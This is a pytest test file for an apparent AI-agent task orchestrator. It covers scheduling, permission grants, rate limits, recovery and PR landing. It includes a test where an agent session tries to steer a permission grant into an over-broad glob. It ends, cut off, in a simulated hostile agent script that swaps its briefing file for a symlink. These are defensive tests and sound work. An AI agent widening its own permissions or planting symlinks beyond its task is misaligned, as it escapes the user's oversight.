import asyncio
import json
import pytest
import sys
import subprocess
import time

from conftest import git, run

from workgang.engine import Engine
from workgang.models import InboxType, Kind, Mode, Status
from workgang.runner.fake import FakeRunner


def plan_of(engine):
    g = engine.create_goal("Ship it", auto_plan=False)
    return engine.create_plan(g.id, "Main plan", with_planner=False)


def test_build_task_merges_to_main(engine, repo):
    p = plan_of(engine)
    a = engine.create_task(p.id, "First", "build", "fake: write src/a.txt alpha\nfake: commit add a")
    b = engine.create_task(p.id, "Second", "build", depends_on=[a.id])

    async def go():
        await engine.wait_idle()

    run(go())
    assert engine.store.task(a.id).status == Status.DONE
    assert engine.store.task(b.id).status == Status.DONE
    assert (repo / "src" / "a.txt").read_text().strip() == "alpha"
    assert (repo / "fake" / f"{b.id}.txt").exists()
    assert not engine.git.worktree_exists(a.id)
    tags = [t["task_id"] for t in engine.git.rollback_tags()]
    assert set(tags) == {a.id, b.id}
    # outcome written back to the spec file
    assert "Fake outcome" in (repo / ".workgang/plans" / p.id / "tasks" / f"{a.id}.md").read_text()
    assert git(repo, "status", "--porcelain") == ""


def test_question_flow_records_decision(engine, repo):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Ask", "grill", "fake: ask Which database?")

    async def go():
        await engine.wait_idle()
        assert engine.store.task(t.id).status == Status.NEEDS_INPUT
        (item,) = engine.store.inbox()
        assert item.type == InboxType.QUESTION
        await engine.respond(item.id, {"answers": {"q1": "SQLite"}})
        await engine.wait_idle()

    run(go())
    assert engine.store.task(t.id).status == Status.DONE
    decisions = (repo / ".workgang/context/decisions.md").read_text()
    assert "Which database?" in decisions and "SQLite" in decisions


def test_unattended_skips_human_tasks(engine):
    p = plan_of(engine)
    g = engine.create_task(p.id, "Ask", "grill", "fake: ask Q?")
    b = engine.create_task(p.id, "Build", "build")
    engine.set_mode(Mode.UNATTENDED)

    async def go():
        await engine.wait_idle()

    run(go())
    assert engine.store.task(b.id).status == Status.DONE
    assert engine.store.task(g.id).status == Status.READY


def test_schedule_reasons_follow_a_fake_run(engine):
    p = plan_of(engine)
    a = engine.create_task(p.id, "A", "build", "fake: write src/a.txt a\nfake: commit a",
                           scope=["src/**"])
    b = engine.create_task(p.id, "B", "build", depends_on=[a.id])
    g = engine.create_task(p.id, "Ask", "grill", "fake: ask Q?")
    engine.set_mode(Mode.UNATTENDED)
    engine.refresh()
    before = engine.schedule().reasons
    assert before[a.id]["rule"] == "starting" and before[b.id]["tasks"] == [a.id]
    assert before[g.id]["rule"] == "mode_kind"
    run(engine.wait_idle())
    after = engine.schedule().reasons
    assert after[a.id]["rule"] == after[b.id]["rule"] == "finished"
    assert after[g.id]["rule"] == "mode_kind"


def test_attended_prefers_human_tasks(engine):
    p = plan_of(engine)
    engine.create_task(p.id, "Build", "build")
    g = engine.create_task(p.id, "Ask", "grill")
    engine.refresh()
    assert engine.candidates()[0].id == g.id


def test_planner_proposes_and_review_activates(engine):
    g = engine.create_goal("Make app")
    planner = [t for t in engine.store.tasks() if t.kind == Kind.PLAN][0]
    proposal = [{"key": "a", "title": "Design", "kind": "review"},
                {"key": "b", "title": "Build", "kind": "build", "depends_on": ["a"], "scope": ["fake/**"],
                 "description": "Acceptance criteria:\n- it builds"}]
    engine.store.update_task(planner.id, body=f"fake: propose {json.dumps(proposal)}\n"
                                              f"fake: review .workgang/reviews/{planner.id}.md")

    async def go():
        await engine.wait_idle()
        drafts = [t for t in engine.store.tasks() if t.status == Status.DRAFT]
        assert len(drafts) == 2
        (item,) = engine.store.inbox()
        assert item.type == InboxType.REVIEW and len(item.payload["drafts"]) == 2
        engine.store.add_comment(planner.id, "Looks fine", quote="Please approve")
        await engine.respond(item.id, {"verdict": "approve"})
        # review/build drafts now live; review task fakes complete without doc; build follows
        await engine.wait_idle()

    run(go())
    assert engine.store.task(planner.id).status == Status.DONE
    statuses = {t.title: t.status for t in engine.store.tasks()}
    assert statuses["Design"] == Status.DONE and statuses["Build"] == Status.DONE
    assert (engine.repo / ".workgang/reviews" / f"{planner.id}.md").exists()
    assert g.id


def test_review_request_changes_resumes(engine):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Doc", "review", "fake: review .workgang/reviews/doc.md")

    async def go():
        await engine.wait_idle()
        (item,) = engine.store.inbox()
        await engine.respond(item.id, {"verdict": "changes", "text": "More detail"})
        task = engine.store.task(t.id)
        assert task.status == Status.READY and "More detail" in task.pending_message
        await engine.wait_idle()

    run(go())
    assert engine.store.task(t.id).status == Status.DONE


def test_permission_request_and_grant(engine):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Clean", "build", "fake: permission make clean")

    async def go():
        await engine.wait_idle()
        (item,) = engine.store.inbox()
        assert item.type == InboxType.PERMISSION
        assert item.payload["suggest"] == "Bash(make clean*)"
        await engine.respond(item.id, {"decision": "always", "scope": "project"})
        await engine.wait_idle()

    run(go())
    assert engine.store.task(t.id).status == Status.DONE
    assert engine.granted_patterns() == {"build": ["Bash(make clean*)"]}   # a project grant: every build task


def test_always_without_a_scope_grants_this_task_only(engine):
    """T122 (security finding M1): "always" defaults to the narrowest scope, the task, not every task of the kind."""
    p = plan_of(engine)
    t = engine.create_task(p.id, "Clean", "build", "fake: permission make clean")
    other = engine.create_task(p.id, "Other", "build", "fake: permission make clean", depends_on=[t.id])

    async def go():
        await engine.wait_idle()
        (item,) = engine.store.inbox()
        await engine.respond(item.id, {"decision": "always"})
        (g,) = engine.list_grants(task_id=t.id)
        assert g["scope"] == "task" and g["scope_ref"] == t.id and g["pattern"] == "Bash(make clean*)"
        await engine.wait_idle()

    run(go())
    assert engine.store.task(t.id).status == Status.DONE
    assert engine.granted_patterns() == {}                                  # nothing project-wide
    assert engine.store.task(other.id).status == Status.NEEDS_INPUT        # the next task still asks


def test_a_session_cannot_steer_the_suggested_grant(engine):
    """T122: a command made of glob characters (``[!z]*``) used to be suggested as ``Bash([!z]**)``, which matches
    nearly every command, one click from a grant. Nothing the session wrote is used as a glob now."""
    import pytest
    p = plan_of(engine)
    t = engine.create_task(p.id, "Steer", "build", "fake: permission [!z]*")

    async def go():
        await engine.wait_idle()
        (item,) = engine.store.inbox()
        assert item.payload["suggest"] == ""
        with pytest.raises(ValueError, match="too broad"):          # falling back to the command itself fails too
            await engine.respond(item.id, {"decision": "always"})
        for broad in ("Bash([!z]**)", "Bash(*-*)", "Bash(*;*)"):
            with pytest.raises(ValueError, match="too broad"):
                await engine.respond(item.id, {"decision": "always", "pattern": broad})
        assert engine.store.inbox_item(item.id).open and engine.store.grants() == []

    run(go())
    assert engine.store.task(t.id).status == Status.NEEDS_INPUT


def test_gate_failure_fix_loop_then_error(engine, repo):
    (repo / ".workgang/config.toml").write_text(
        (repo / ".workgang/config.toml").read_text().replace('sys.exit(0)', 'sys.exit(1)'))
    from workgang.config import Config
    engine.config = Config.load(repo)
    p = plan_of(engine)
    t = engine.create_task(p.id, "Breaks", "build")

    async def go():
        await engine.wait_idle()

    run(go())
    task = engine.store.task(t.id)
    assert task.status == Status.ERROR
    assert task.fix_attempts == 2
    assert any(i.type == InboxType.ERROR for i in engine.store.inbox())
    assert engine.git.worktree_exists(t.id)   # kept for diagnosis


def test_error_then_retry(engine):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Flaky", "build", "fake: fail boom\nfake: write x.txt ok")

    async def go():
        await engine.wait_idle()
        assert engine.store.task(t.id).status == Status.ERROR
        await engine.task_action(t.id, "retry")
        await engine.wait_idle()

    run(go())
    assert engine.store.task(t.id).status == Status.DONE


def test_external_task(engine):
    p = plan_of(engine)
    ext = engine.create_task(p.id, "Get data", "external")
    after = engine.create_task(p.id, "Use data", "build", depends_on=[ext.id])

    async def go():
        await engine.wait_idle()
        assert engine.store.task(ext.id).status == Status.WAITING_EXTERNAL
        (item,) = engine.store.inbox()
        await engine.respond(item.id, {"note": "file is at data/x.csv"})
        await engine.wait_idle()

    run(go())
    assert engine.store.task(after.id).status == Status.DONE
    assert engine.store.task(ext.id).outcome == "file is at data/x.csv"


def test_usage_limit_pauses_scheduling(engine):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Limited", "build", "fake: limit")

    async def go():
        await engine.wait_idle()

    run(go())
    task = engine.store.task(t.id)
    assert task.status == Status.READY and task.pending_message
    assert engine.paused_until > time.time()
    assert "usage limit" in engine.capacity_reason()


def _status_trail(engine, task_id):
    return [(e["prev_state"], e["new_state"], e["actor"]) for e in engine.store.events(task_id) if e["type"] == "status"]


def test_rate_limit_with_retry_after_parks_with_an_inbox_note_and_resumes_by_itself(engine, repo):
    """T10: a usage limit the backend reports with its reset time. No fix attempt, no error: the task waits as ready,
    the inbox says when work resumes, and the note closes by itself when the task starts again."""
    p = plan_of(engine)
    t = engine.create_task(p.id, "Limited", "build", "fake: write a.txt a\nfake: limit 90\nfake: write b.txt b")
    other = engine.create_task(p.id, "Other", "build")
    engine.config.data["limits"]["max_parallel"] = 1     # the limited task (created first) runs first
    run(engine.wait_idle())
    task = engine.store.task(t.id)
    assert task.status == Status.READY and task.fix_attempts == 0 and task.session_id
    assert 80 < engine.paused_until - time.time() <= 90
    (item,) = engine.store.inbox(task_id=t.id)
    assert item.type == InboxType.ERROR and item.payload["kind"] == "rate_limit"
    assert 80 < item.payload["retry_after_s"] <= 90 and item.payload["retry_at"] == pytest.approx(engine.paused_until)
    assert "retry after" in item.payload["reason"] and "estimate" not in item.payload["reason"]
    reasons = engine.schedule().reasons
    assert reasons[t.id]["rule"] == "usage_limit" and reasons[other.id]["rule"] == "usage_limit"
    assert [e["data"]["code"] for e in engine.store.events(t.id) if e["type"] == "session"
            and e["data"].get("event") == "failed"] == ["rate_limited"]
    assert _status_trail(engine, t.id)[-1] == ("running", "ready", "backend")

    engine.store.set_setting("paused_until", time.time() - 1)    # the limit resets
    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.DONE and engine.store.task(other.id).status == Status.DONE
    assert engine.store.task(t.id).fix_attempts == 0 and (repo / "b.txt").exists()
    closed = engine.store.inbox_item(item.id)
    assert not closed.open and closed.response == {"closed": "the task started again"}
    assert not [s for s in _status_trail(engine, t.id) if s[1] == "error"]


def test_rate_limit_without_a_reset_time_estimates_and_retry_lifts_it(engine, repo):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Limited", "build", "fake: limit\nfake: write b.txt b")
    run(engine.wait_idle())
    (item,) = engine.store.inbox(task_id=t.id)
    assert "an estimate" in item.payload["reason"]        # limits.usage_limit_backoff_min
    run(engine.respond(item.id, {"action": "retry"}))     # the user knows better: try now
    assert engine.paused_until == 0
    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.DONE and (repo / "b.txt").exists()
    assert any(e["type"] == "rate_limit" and e["data"].get("cleared_by") == "user" for e in engine.store.events(t.id))


def test_expired_sign_in_parks_the_task_and_holds_every_session(engine, repo):
    """T10: an authentication failure is the user's to fix, not the task's: needs_input with one clear inbox item,
    the session kept, no fix attempt, and no other session starts until the user renews the sign-in."""
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write a.txt a\nfake: commit a\nfake: auth\n"
                                                    "fake: write b.txt b")
    run(engine.wait_idle())
    task = engine.store.task(t.id)
    assert task.status == Status.NEEDS_INPUT and task.fix_attempts == 0 and task.session_id
    (item,) = engine.store.inbox(task_id=t.id)
    assert item.type == InboxType.ERROR and item.payload["kind"] == "auth"
    assert "sign-in failed" in item.payload["reason"] and "OAuth token has expired" in item.payload["reason"]
    assert _status_trail(engine, t.id)[-1] == ("running", "needs_input", "backend")
    assert any(e["type"] == "auth_failed" for e in engine.store.events(t.id))
    assert [r["result"] for r in engine.store.runs(task_id=t.id)] == ["auth"]

    later = engine.create_task(p.id, "Later", "build")      # nothing else starts meanwhile
    run(engine.wait_idle())
    assert engine.store.task(later.id).status == Status.READY
    assert engine.schedule().reasons[later.id]["rule"] == "auth"

    run(engine.respond(item.id, {"action": "retry"}))       # signed in again
    run(engine.wait_idle())
    for x in (t.id, later.id):
        assert engine.store.task(x).status == Status.DONE and engine.store.task(x).fix_attempts == 0
    assert (repo / "b.txt").exists() and engine.store.get_setting("auth_failed") is None
    assert "Continue where you left off" in next(c for c in reversed(engine.runner.calls) if c["task"] == t.id)["message"]
    assert not [s for s in _status_trail(engine, t.id) if s[1] == "error"]


def test_rejecting_a_task_parked_on_sign_in_releases_the_others(engine):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: auth")
    run(engine.wait_idle())
    (item,) = engine.store.inbox(task_id=t.id)
    later = engine.create_task(p.id, "Later", "build")
    run(engine.respond(item.id, {"action": "reject"}))
    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.REJECTED and engine.store.task(later.id).status == Status.DONE


AUTH_FAIL_SCRIPT = r'''
import sys
print("Working...")
print('API Error: 401 {"type":"error","error":{"type":"authentication_error","message":"invalid x-api-key"}}')
sys.exit(1)
'''

LIMIT_FAIL_SCRIPT = r'''
import sys
print("Error: 429 Too Many Requests; retry-after: 120")
sys.exit(1)
'''


@pytest.mark.parametrize("script, kind", [(AUTH_FAIL_SCRIPT, "auth"), (LIMIT_FAIL_SCRIPT, "rate_limit")])
def test_cli_agent_failures_are_classified(engine, tmp_path, script, kind):
    """The CLI runner reads a failed agent's last output: a sign-in or rate-limit failure gets its structured code."""
    path = tmp_path / "agent.py"
    path.write_text(script, encoding="utf-8")
    engine.config.data["agents"] = {"py": {"type": "cli", "command": [sys.executable, str(path), "{prompt}"]}}
    t = engine.create_task(plan_of(engine).id, "Agent task", "build", agent="py")
    run(engine.wait_idle())
    (item,) = engine.store.inbox(task_id=t.id)
    assert item.payload["kind"] == kind
    task = engine.store.task(t.id)
    assert task.status == (Status.NEEDS_INPUT if kind == "auth" else Status.READY) and task.fix_attempts == 0
    if kind == "rate_limit":
        assert 100 < item.payload["retry_after_s"] <= 120


def test_failure_classification():
    from workgang.runner.protocol import FAILURE_CODES, classify_exception, classify_failure, retry_after
    assert {"auth", "rate_limited", "network", "session_not_found"} <= set(FAILURE_CODES)
    assert classify_failure("OAuth token has expired. Please run /login") == "auth"
    assert classify_failure("anything", status=401) == "auth"
    assert classify_failure("Claude AI usage limit reached|1767225600") == "rate_limited"
    assert classify_failure("anything", status=429) == "rate_limited"
    assert classify_failure("API Error: Connection error.") == "network"
    assert classify_failure("getaddrinfo ENOTFOUND api.anthropic.com") == "network"
    assert classify_failure("No conversation found with session ID: abc") == "session_not_found"
    assert classify_failure("tests failed: 3 errors") is None
    assert classify_exception(ConnectionResetError("peer")) == "network"
    assert classify_exception(TimeoutError()) == "network"
    assert classify_exception(RuntimeError("boom")) is None
    assert retry_after("Retry-After: 30", now=0) == 30 and retry_after("try again in 2 minutes", now=0) == 120
    assert retry_after("no hint here") is None


def test_nudge_path_errors(engine):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Silent", "build", "fake: noop")

    async def go():
        await engine.wait_idle()

    run(go())
    assert engine.store.task(t.id).status == Status.ERROR


def test_rollback_reopens(engine, repo):
    p = plan_of(engine)
    a = engine.create_task(p.id, "A", "build")
    b = engine.create_task(p.id, "B", "build", depends_on=[a.id])

    async def go():
        await engine.wait_idle()
        engine.set_mode(Mode.PAUSED)
        reopened = await engine.rollback(a.id)
        assert sorted(reopened) == sorted([a.id, b.id])

    run(go())
    assert not (repo / "fake" / f"{a.id}.txt").exists()
    assert engine.store.task(a.id).status == Status.READY


def test_recovery_after_crash(engine):
    p = plan_of(engine)
    t = engine.create_task(p.id, "A", "build")
    engine.refresh()
    engine.store.set_status(t.id, Status.RUNNING, session_id="abc")
    engine.recover()
    task = engine.store.task(t.id)
    assert task.status == Status.READY and "restarted" in task.pending_message


def _merging_without_op(engine, repo, land):
    """A task left `merging` with no merge operation (0.2 and earlier, or during the reviewer step)."""
    p = plan_of(engine)
    t = engine.create_task(p.id, "A", "build")
    engine.refresh()
    engine.store.set_status(t.id, Status.RUNNING, session_id="abc")
    wt = engine.git.create_worktree(t.id)
    (wt / "a.txt").write_text("work\n")
    git(wt, "add", "a.txt")
    git(wt, "commit", "-m", "task work")
    if land:   # the old gate landed it, then the process died before recording anything
        git(repo, "tag", "-f", f"workgang/pre-{t.id}", "main")
        git(repo, "merge", "--ff-only", f"workgang/{t.id}")
    engine.store.set_status(t.id, Status.MERGING)
    return t


def test_recovery_finishes_a_merging_task_whose_work_landed(engine, repo):
    t = _merging_without_op(engine, repo, land=True)
    e2 = Engine(repo, runner=FakeRunner())
    e2.recover()
    run(e2.wait_idle())
    task = e2.store.task(t.id)
    assert task.status == Status.DONE and not task.pending_message
    assert git(repo, "log", "--format=%s", "main").splitlines().count("task work") == 1
    assert [c["subject"] for c in e2.store.commits(task_id=t.id)].count("task work") == 1
    assert [e["data"]["code"] for e in e2.store.events(t.id) if e["type"] == "reconcile"] == ["landed_without_op"]
    assert sum(1 for e in e2.store.events(t.id) if e["type"] == "merged") == 1
    assert not e2.git.worktree_exists(t.id) and e2.store.merge_ops(t.id) == []


def test_recovery_sends_an_unlanded_merging_task_back(engine, repo):
    t = _merging_without_op(engine, repo, land=False)
    e2 = Engine(repo, runner=FakeRunner())
    e2.recover()
    task = e2.store.task(t.id)
    assert task.status == Status.READY and "during the merge" in task.pending_message
    assert e2.git.worktree_exists(t.id) and not (repo / "a.txt").exists()


def test_takeover_then_done(engine, repo):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Ask", "build", "fake: ask Q?")

    async def go():
        await engine.wait_idle()
        info = await engine.takeover_start(t.id)
        assert info["session_id"] == f"fake-{t.id}-0"
        (engine.git.worktree_path(t.id) / "manual.txt").write_text("by hand")
        await engine.takeover_end(t.id, "done", "did it myself")

    run(go())
    task = engine.store.task(t.id)
    assert task.status == Status.DONE and task.outcome == "did it myself"
    assert (repo / "manual.txt").exists()


def test_sync_from_hand_written_files(engine, repo):
    d = repo / ".workgang/plans/P9/tasks"
    d.mkdir(parents=True)
    (repo / ".workgang/plans/P9/plan.md").write_text("---\nid: P9\ngoal: G1\ntitle: Manual\n---\nbody\n")
    (d / "T50.md").write_text("---\nid: T50\ntitle: Hand made\nkind: build\n---\nDo it\n")
    engine.sync_from_files()
    assert engine.store.task("T50").title == "Hand made"
    assert engine.store.next_id("T") == "T51"


def test_missing_api_key_blocks_scheduling(engine, monkeypatch):
    monkeypatch.delenv("ANTHROPIC_API_KEY", raising=False)
    engine.config.data["claude"]["runner"] = "claude"
    assert "ANTHROPIC_API_KEY" in engine.capacity_reason()
    monkeypatch.setenv("ANTHROPIC_API_KEY", "k")
    assert engine.capacity_reason() is None
    engine.config.data["claude"].update(runner="claude", auth="subscription")
    monkeypatch.delenv("ANTHROPIC_API_KEY")
    assert engine.capacity_reason() is None


def test_endpoint_and_local_modes_gate_scheduling(engine, monkeypatch):
    monkeypatch.delenv("ANTHROPIC_API_KEY", raising=False)
    monkeypatch.delenv("GW_KEY", raising=False)
    engine.config.data["claude"].update(runner="claude", auth="endpoint", base_url="https://gw.example.com",
                                        api_key_env="GW_KEY")
    assert "GW_KEY" in engine.capacity_reason()
    monkeypatch.setenv("GW_KEY", "k")
    assert engine.capacity_reason() is None
    engine.config.data["claude"].update(auth="local", base_url="", api_key_env="")
    assert "claude.model" in engine.capacity_reason()
    engine.config.data["claude"]["model"] = "qwen3-coder"
    assert engine.capacity_reason() is None
    assert "qwen3-coder" in engine.snapshot()["config"]["auth_label"]


# ---- models, effort and tier escalation ---------------------------------------------------------
def _reload(engine, repo, extra):
    from workgang.config import Config
    cfg = repo / ".workgang/config.toml"
    cfg.write_text(cfg.read_text() + "\n" + extra)
    engine.config = Config.load(repo)


def test_model_effort_and_escalation_after_failed_fix(engine, repo):
    _reload(engine, repo, '[models]\nkinds = { grill = "haiku" }\nefforts = { build = "high" }\n')
    engine.config.data["gate"]["reviewer"] = True
    p = plan_of(engine)
    t = engine.create_task(p.id, "Build", "build", "fake: reviewer changes add a test\n"
                                                   "fake: reviewer changes still missing\nfake: reviewer approve",
                           model="haiku")
    g = engine.create_task(p.id, "Grill", "grill")
    assert engine.model_for(engine.store.task(g.id)) == ("haiku", "")

    run(engine.wait_idle())
    task = engine.store.task(t.id)
    assert task.status == Status.DONE
    work = [c for c in engine.runner.calls if c["task"] == t.id and c["role"] == "task"]
    reviews = [c for c in engine.runner.calls if c["task"] == t.id and c["role"] == "reviewer"]
    assert [c["model"] for c in work] == ["haiku", "haiku", "sonnet"]   # escalated once the fix failed
    assert all(c["effort"] == "high" for c in work)
    assert len(reviews) == 3
    assert "still missing" in work[2]["message"]
    assert task.tier == 1 and task.fix_attempts == 2
    assert any(e["type"] == "escalate" for e in engine.store.events(t.id))
    spec = (repo / ".workgang/plans" / p.id / "tasks" / f"{t.id}.md").read_text()
    assert "model: haiku" in spec


def test_escalation_ladder(engine):
    assert engine.escalated("claude-haiku-4-5", 1) == "sonnet"
    assert engine.escalated("opus", 3) == "opus"
    assert engine.escalated("", 1) == "opus"            # unset counts as models.assume (sonnet)
    assert engine.escalated("qwen3-coder", 1) == "qwen3-coder"   # not on the ladder: unchanged


def test_bad_effort_and_unknown_agent_are_refused(engine):
    import pytest
    p = plan_of(engine)
    with pytest.raises(ValueError):
        engine.create_task(p.id, "x", "build", effort="extreme")
    with pytest.raises(ValueError):
        engine.create_task(p.id, "x", "build", agent="nobody")


# ---- reviewer ------------------------------------------------------------------------------------
def test_reviewer_failure_goes_to_error(engine, repo):
    engine.config.data["gate"]["reviewer"] = True
    p = plan_of(engine)
    t = engine.create_task(p.id, "Build", "build", "fake: reviewer fail model overloaded")
    run(engine.wait_idle())
    task = engine.store.task(t.id)
    assert task.status == Status.ERROR and "without a verdict" in task.error
    assert not (repo / "fake" / f"{t.id}.txt").exists()   # nothing merged


# ---- notifications -------------------------------------------------------------------------------
def test_inbox_item_sends_webhook(engine, repo, monkeypatch):
    import json as _json
    from workgang import notify
    sent = []

    class Resp:
        def close(self):
            pass

    monkeypatch.setattr(notify.urllib.request, "urlopen", lambda req, timeout=0: sent.append(req) or Resp())
    monkeypatch.setenv("WG_HOOK", "https://hooks.example.com/x")
    _reload(engine, repo, '[notify]\nwebhook_url_env = "WG_HOOK"\nformat = "slack"\n'
                          'base_url = "http://127.0.0.1:8765"\n')
    engine.notifier.synchronous = True
    p = plan_of(engine)
    t = engine.create_task(p.id, "Ask", "grill", "fake: ask Which database?")
    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.NEEDS_INPUT
    assert len(sent) == 1
    body = _json.loads(sent[0].data)
    assert f"{t.id} has a question" in body["text"] and "Which database?" in body["text"]
    assert "http://127.0.0.1:8765/#/inbox" in body["text"]


# ---- messages to running sessions --------------------------------------------------------------
async def _until_running(engine, *ids, timeout=30.0):
    import asyncio
    end = time.monotonic() + timeout
    while time.monotonic() < end:
        await engine.tick()
        if all(i in engine.mailboxes for i in ids):
            return
        await asyncio.sleep(0.02)
    raise AssertionError("tasks did not start")


def test_message_and_broadcast_reach_running_sessions(engine, repo):
    import asyncio
    p = plan_of(engine)
    a = engine.create_task(p.id, "A", "build", "fake: wait_mail 3\nfake: mail a.txt")
    b = engine.create_task(p.id, "B", "build", "fake: wait_mail 3\nfake: mail b.txt")
    later = engine.create_task(p.id, "Later", "build", depends_on=[a.id])

    async def go():
        await _until_running(engine, a.id, b.id)
        assert engine.send_message(a.id, "use tabs") == "live"
        assert engine.broadcast("main moved; rebase") == {a.id: "live", b.id: "live"}
        assert engine.send_message(later.id, "remember the docs") == "queued"
        await asyncio.gather(*engine.running.values())
        await engine.wait_idle()

    run(go())
    assert "use tabs" in (repo / "a.txt").read_text()
    assert "main moved; rebase" in (repo / "b.txt").read_text()
    first = next(c for c in engine.runner.calls if c["task"] == later.id)
    assert "remember the docs" in first["message"] and "What happened since" in first["message"]
    assert engine.store.task(later.id).status == Status.DONE


# ---- shared notes --------------------------------------------------------------------------------
def test_notes_reach_parallel_sessions_and_later_briefings(engine, repo):
    p = plan_of(engine)
    # A shares its note only once B's session is live: notes go to sessions running at that moment, and
    # on slow runners (Windows CI) B could otherwise register after a fixed sleep in A had already elapsed.
    a = engine.create_task(p.id, "API", "build", "fake: wait_mail 10\nfake: note interface POST /users returns {id}")
    b = engine.create_task(p.id, "UI", "build", "fake: wait_mail 10\nfake: mail b.txt")
    c = engine.create_task(p.id, "Docs", "build", depends_on=[a.id])

    async def go():
        await _until_running(engine, a.id, b.id, timeout=30)
        assert engine.send_message(a.id, "go ahead") == "live"
        await engine.wait_idle()

    run(go())
    assert "POST /users returns {id}" in (repo / "b.txt").read_text()
    brief = next(x for x in engine.runner.calls if x["task"] == c.id)["message"]
    assert "Notes shared by other tasks" in brief and "POST /users" in brief
    assert "Notes shared with other tasks" in engine.store.task(a.id).outcome
    assert engine.store.notes(task_id=a.id)[0]["kind"] == "interface"


# ---- pull request landing ------------------------------------------------------------------------
class FakeGitHub:
    def __init__(self):
        self.created = []
        self.statuses = []

    def create_pr(self, branch, base, title, body, draft=False):
        self.created.append((branch, base, title))
        return 7, "https://github.com/o/r/pull/7"

    def status(self, number):
        return self.statuses.pop(0)

    def failed_log(self, url, max_chars=6000):
        return "E   assert 1 == 2"


def test_pr_landing_ci_feedback_and_merge(engine, repo, tmp_path):
    from workgang.github import PrStatus
    origin = tmp_path / "origin.git"
    git(tmp_path, "init", "--bare", "-b", "main", str(origin))
    git(repo, "remote", "add", "origin", str(origin))
    git(repo, "push", "-u", "origin", "main")
    _reload(engine, repo, '[pr]\nci_retries = 1\n')
    engine.config.data["git"]["land"] = "pr"
    engine.github = gh = FakeGitHub()
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write feat.txt v1\nfake: commit feat")

    async def go():
        await engine.wait_idle()
        task = engine.store.task(t.id)
        assert task.status == Status.PR_OPEN and task.pr_number == 7
        assert gh.created == [(f"workgang/{t.id}", "main", f"{t.id}: Feature")]
        assert "feat.txt" in git(origin, "ls-tree", "-r", "--name-only", f"workgang/{t.id}")
        # CI fails: the session gets the log and fixes it; the push updates the same PR
        gh.statuses.append(PrStatus(state="OPEN", head_sha="abc",
                                    failed_checks=[{"name": "tests", "url": "https://x/actions/runs/1/job/2"}]))
        await engine.poll_prs(force=True)
        task = engine.store.task(t.id)
        assert task.status == Status.READY and "assert 1 == 2" in task.pending_message
        await engine.wait_idle()
        assert engine.store.task(t.id).status == Status.PR_OPEN
        assert len(gh.created) == 1
        # a reviewer comments: it goes to the session too
        gh.statuses.append(PrStatus(state="OPEN", head_sha="def", feedback=[
            {"id": "comment:1", "author": "tom", "kind": "comment", "body": "rename feat", "path": ""}]))
        await engine.poll_prs(force=True)
        assert "rename feat" in engine.store.task(t.id).pending_message
        await engine.wait_idle()
        # merged on GitHub (simulated by pushing the branch to main)
        git(repo, "push", "origin", f"workgang/{t.id}:main")
        gh.statuses.append(PrStatus(state="MERGED", head_sha="def"))
        await engine.poll_prs(force=True)

    run(go())
    task = engine.store.task(t.id)
    assert task.status == Status.DONE
    assert (repo / "feat.txt").exists()
    assert not engine.git.worktree_exists(t.id)
    assert any(e["type"] == "pr" and e["data"]["state"] == "merged" for e in engine.store.events(t.id))


def test_pr_closed_goes_to_error(engine, repo, tmp_path):
    from workgang.github import PrStatus
    origin = tmp_path / "origin.git"
    git(tmp_path, "init", "--bare", "-b", "main", str(origin))
    git(repo, "remote", "add", "origin", str(origin))
    git(repo, "push", "-u", "origin", "main")
    engine.config.data["git"]["land"] = "pr"
    engine.github = gh = FakeGitHub()
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build")
    run(engine.wait_idle())
    gh.statuses.append(PrStatus(state="CLOSED"))
    run(engine.poll_prs(force=True))
    assert engine.store.task(t.id).status == Status.ERROR
    assert any(i.payload.get("kind") == "pr_closed" for i in engine.store.inbox())


# ---- agent CLIs ----------------------------------------------------------------------------------
AGENT_SCRIPT = r'''
import pathlib, subprocess, sys
brief = pathlib.Path(".workgang-briefing.md").read_text(encoding="utf-8")
pathlib.Path("agent.txt").write_text("written by the agent\n", encoding="utf-8")
subprocess.run(["git", "add", "agent.txt"], check=True)
subprocess.run(["git", "commit", "-qm", "agent work"], check=False)
print("session id: 11111111-2222-3333-4444-555555555555")
print("WORKGANG-NOTE: convention files are UTF-8")
if "Use SQLite" in brief or "Which database" not in brief and "ASK" not in brief:
    print("WORKGANG-RESULT: done")
    print("Added agent.txt.")
else:
    print("WORKGANG-RESULT: question Which database?")
'''


def test_cli_agent_runs_and_reports(engine, repo, tmp_path):
    import sys
    script = tmp_path / "agent.py"
    script.write_text(AGENT_SCRIPT)
    engine.config.data["agents"] = {"py": {"type": "cli", "command": [sys.executable, str(script), "{prompt}"]}}
    p = plan_of(engine)
    t = engine.create_task(p.id, "Agent task", "build", "ASK first", agent="py")

    async def go():
        await engine.wait_idle()
        assert engine.store.task(t.id).status == Status.NEEDS_INPUT
        (item,) = engine.store.inbox()
        # T41: the item says why there was no live window and no answer options
        limits = item.payload["limitations"]
        assert len(limits) == 2 and "agent 'py'" in limits[0] and "`live_questions`" in limits[0]
        assert "`markers`" in limits[1] and "own words" in limits[1]
        await engine.respond(item.id, {"answers": {"q1": "Use SQLite"}})
        await engine.wait_idle()

    run(go())
    task = engine.store.task(t.id)
    assert task.status == Status.DONE, task.error
    assert (repo / "agent.txt").exists()
    assert not (repo / ".workgang-briefing.md").exists()   # excluded from git, never merged
    assert "Added agent.txt." in task.outcome
    assert engine.store.notes(task_id=t.id)[0]["text"] == "files are UTF-8"


PLANTING_AGENT = r'''
import os, pathlib, sys
brief = pathlib.Path(".workgang-briefing.md")
if "Use SQLite" in brief.read_text(encoding="utf-8"):
    print("WORKGANG-RESULT: done")
    print("Should never run.")
    sys.exit(0)
brief.unlink()
try:
    os.symlink(sys.argv[1], brief)
except OSError:
